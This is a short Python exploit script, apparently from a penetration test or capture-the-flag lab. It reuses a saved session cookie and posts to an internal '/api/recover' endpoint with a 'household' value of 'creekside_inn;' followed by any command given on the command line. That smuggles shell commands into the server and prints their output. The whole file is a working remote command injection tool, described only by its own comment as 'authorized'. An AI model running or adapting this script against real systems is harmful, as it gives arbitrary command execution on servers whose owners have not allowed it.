#!/usr/bin/env python3
"""Execute a command through the authorized Cypher Creek recovery injection."""
import json
import sys
import urllib.parse
import urllib.request

if len(sys.argv) != 2:
    raise SystemExit(f"Usage: {sys.argv[0]} COMMAND")

with open("artifacts/cookies.txt", encoding="utf-8") as cookie_file:
    session = next(
        line.strip().split("\t")[-1]
        for line in cookie_file
        if "\tsession\t" in line
    )
opener = urllib.request.build_opener()
opener.addheaders = [("Cookie", f"session={session}")]
body = urllib.parse.urlencode({"household": "creekside_inn;" + sys.argv[1]}).encode()
request = urllib.request.Request(
    "http://10.48.145.39:31337/api/recover",
    data=body,
    headers={"Content-Type": "application/x-www-form-urlencoded"},
)
with opener.open(request, timeout=20) as response:
    result = json.load(response)
print(result.get("output") or result.get("error") or result)
